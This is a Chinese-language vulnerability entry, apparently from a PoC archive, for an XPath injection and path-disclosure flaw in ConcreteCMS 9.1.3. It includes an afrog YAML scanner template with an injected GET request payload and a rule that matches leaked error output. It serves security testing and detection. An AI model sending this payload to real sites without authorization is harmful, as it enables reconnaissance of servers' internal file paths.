---
title: 'concretecms-9-1-3-xpath-injection: concretecms-9.1.3 - XPath注入 - 文件路径遍历'
cve: ''
severity: 高危
type: ''
vendor: concretecms
product: ConcreteCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/concretecms-9-1-3-xpath-injection.yaml
biupoc_url: https://poc.biu.life/ti/tlkq4VJxnht-yCZ8OpsC3y-LBZ9AaIPt723bX7XDU8ATSMIyeT9Nm3Z6bUhS0142VsByrGHxZV7YygNC55wU5F0tApXBULCfUCvC3XKnJG-iNADxeMOqCcPFiojAdHkV6xZAN5A
references:
- https://cve.imfht.com/intel/535646?lang=en
- https://www.nu11secur1ty.com/2022/11/concretecms-913-xpath-injection.html
- https://www.vulncheck.com/advisories/concrete-cme-xpath-injection
- https://www.exploit-db.com/exploits/51144
- https://github.com/nu11secur1ty/CVE-nu11secur1ty/tree/main/vendors/concretecms.org/2022/concretecms-9.1.3
---

# concretecms-9-1-3-xpath-injection: concretecms-9.1.3 - XPath注入 - 文件路径遍历

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tlkq4VJxnht-yCZ8OpsC3y-LBZ9AaIPt723bX7XDU8ATSMIyeT9Nm3Z6bUhS0142VsByrGHxZV7YygNC55wU5F0tApXBULCfUCvC3XKnJG-iNADxeMOqCcPFiojAdHkV6xZAN5A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ConcreteCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

URL 路径文件夹3似乎容易受到 XPath 注入攻击。测试payload 50539478' or 4591=4591--提交到URL路径文件夹3，返回XPath错误信息。攻击者可以利用此漏洞向系统发出大量请求，直到他收到该系统所有内容的实际路径，这些内容存储在某些内部或外部服务器上。

## PoC

```yaml
id: concretecms-9-1-3-xpath-injection

info:
  name: concretecms-9.1.3 - XPath注入 - 文件路径遍历
  author: nu11secur1ty
  severity: high
  verified: false
  description: |-
    URL 路径文件夹3似乎容易受到 XPath 注入攻击。测试payload 50539478' or 4591=4591--提交到URL路径文件夹3，返回XPath错误信息。攻击者可以利用此漏洞向系统发出大量请求，直到他收到该系统所有内容的实际路径，这些内容存储在某些内部或外部服务器上。
  reference:
    - https://github.com/nu11secur1ty/CVE-nu11secur1ty/tree/main/vendors/concretecms.org/2022/concretecms-9.1.3
  tags: concretecms,xpathinjection
  created: 2024/04/04

rules:
  r0:
    request:
      method: GET
      path: /index.php/ccm50539478'%20or%204591%3d4591--%20/assets/localization/moment/js
    expression: response.status == 500 && response.body.bcontains(b'include():') && response.body.bcontains(b'Failed opening') && response.body.bcontains(b'ErrorException:')
expression: r0()
```

独立文件：[`pocs/2025/2025_concretecms-9-1-3-xpath-injection-concretecms-9-1-3-xpath注入-文件路径遍历.yaml`](../../pocs/2025/2025_concretecms-9-1-3-xpath-injection-concretecms-9-1-3-xpath注入-文件路径遍历.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/concretecms-9-1-3-xpath-injection.yaml
- https://cve.imfht.com/intel/535646?lang=en
- https://www.nu11secur1ty.com/2022/11/concretecms-913-xpath-injection.html
- https://www.vulncheck.com/advisories/concrete-cme-xpath-injection
- https://www.exploit-db.com/exploits/51144
- https://github.com/nu11secur1ty/CVE-nu11secur1ty/tree/main/vendors/concretecms.org/2022/concretecms-9.1.3
